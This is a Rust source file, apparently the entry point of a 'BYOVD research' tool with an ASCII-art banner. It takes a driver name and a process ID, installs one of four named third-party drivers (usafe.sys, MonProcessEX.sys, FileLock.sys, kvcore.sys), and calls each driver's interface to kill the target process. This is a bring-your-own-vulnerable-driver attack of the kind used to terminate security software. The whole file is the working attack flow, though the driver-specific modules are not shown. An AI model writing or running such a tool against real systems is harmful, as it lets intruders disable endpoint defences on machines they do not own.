mod monprocessex;
mod error;
mod minifilter;
mod usafe;
mod ioctl;

mod utils;

mod filelock;

mod filterport;

mod kvcore;

use crate::filelock::FileLockClient;
use crate::kvcore::KvCoreClient;
use crate::monprocessex::MonProcessEX;
use crate::usafe::UsafeClient;
use std::env;

fn main() {
    let _ = crossterm::execute!(
        std::io::stdout(),
        crossterm::style::SetForegroundColor(crossterm::style::Color::Magenta)
    );

    println!(
        r#"
 ____  _  _   __   _  _  ____              ____  ____  ____  ____   __   ____   ___  _  _
(  _ \( \/ ) /  \ / )( \(    \            (  _ \(  __)/ ___)(  __) / _\ (  _ \ / __)/ )( \
 ) _ ( )  / (  O )\ \/ / ) D  ）           )   / ) _) \___ \ ) _) /    \ )   /( (__ ) __ (
(____/(__/   \__/  \__/ (____/            (__\_)(____)(____/(____)\_/\_/(__\_) \___)\_)(_/
 ____  _  _        ____  __    ____  _  _  ____  __ _  ____  ____   __   ____  ____  _  _
(  _ \( \/ )      (  __)(  )  (  __)( \/ )(  __)(  ( \(_  _)(___ \ /  \ (___ \( __ \/ )( \
 ) _ ( )  /        ) _) / (_/\ ) _) / \/ \ ) _) /    /  )(   / __/(  0 ) / __/ (__ () __ (
(____/(__/        (____)\____/(____)\_)(_/(____)\_)__) (__) (____) \__/ (____)(____/\_)(_/

    "#
    );

    // param 1 : BYOVD Driver sys
    let args: Vec<String> = env::args().skip(1).collect();
    if args.len() != 2 {
        println!("[!] Usage: BYOVD_RESEARCH.exe <driver-name> <PID>");
        return;
    }

    let raw_driver_name = &args[0];
    let driver_file_name = if raw_driver_name.ends_with(".sys") {
        raw_driver_name.clone()
    } else {
        format!("{}.sys", raw_driver_name)
    };

    let service_name = driver_file_name.trim_end_matches(".sys");

    // Install Minifilter Driver
    let driver_path = match env::current_exe() {
        Ok(mut path) => {
            path.pop();
            path.push(&driver_file_name);
            path
        }
        Err(e) => {
            println!("[!] Failed to get current exe path: {}", e);
            return;
        }
    };

    if !driver_path.exists() {
        println!("[!] Driver file not found at: {:?}", driver_path);
        return;
    }

    // param 2 target pid
    let target_pid: u32 = match args[1].parse() {
        Ok(pid) => pid,
        Err(_) => {
            println!("[!] Invalid PID");
            return;
        }
    };
    if target_pid == 0 {
        println!("[!] Invalid PID");
        return;
    }

    if driver_file_name.eq_ignore_ascii_case("usafe.sys") {
        // Create a new UsafeClient instance, which installs and starts the driver, then connects to the communication port.
        let client = match UsafeClient::new(service_name, &driver_path) {
            Ok(c) => c,
            Err(e) => {
                println!("[!] Failed to initialize USafe client: {}", e);
                return;
            }
        };

        // Kill the target process by its PID using the UsafeClient.
        match client.kill_process(target_pid) {
            Ok(_) => println!("[+] Successfully killed PID {}", target_pid),
            Err(e) => println!("[!] {}", e),
        }
    } else if driver_file_name.eq_ignore_ascii_case("MonProcessEX.sys") {
        let client = match MonProcessEX::new(&driver_path) {
            Ok(c) => c,
            Err(e) => {
                println!("[!] Failed to initialize MonProcessEX client: {}", e);
                return;
            }
        };

        match client.kill_process(target_pid) {
            Ok(_) => {
                println!("[+] Successfully killed PID {}", target_pid);
            }
            Err(_) => {
                println!("[!] Failed to kill process target pid: {}", target_pid);
            }
        }
    } else if driver_file_name.eq_ignore_ascii_case("FileLock.sys") {
        let client = match FileLockClient::new(&service_name, &driver_path) {
            Ok(c) => c,
            Err(e) => {
                println!("[!] Failed to initialize FileLockClient: {}", e);
                return;
            }
        };

        match client.kill_process(target_pid) {
            Ok(_) => {
                println!(
                    "[+] Successfully requested termination of PID {}",
                    target_pid
                );
            }
            Err(e) => {
                println!("[!] Failed to kill process {}: {}", target_pid, e);
            }
        }
    } else if driver_file_name.eq_ignore_ascii_case("kvcore.sys") {
        let client = match KvCoreClient::new(&service_name, &driver_path) {
            Ok(c) => c,
            Err(e) => {
                println!("[!] Failed to initialize KvCoreClient: {}", e);
                return;
            }
        };

        match client.kill_process(target_pid) {
            Ok(_) => {
                println!(
                    "[+] Successfully requested termination of PID {}",
                    target_pid
                );
            }
            Err(e) => {
                println!("[!] Failed to kill process {}: {}", target_pid, e);
            }
        }
    } else {
        println!("[!] Unsupported driver: {}", driver_file_name);
        return;
    }
}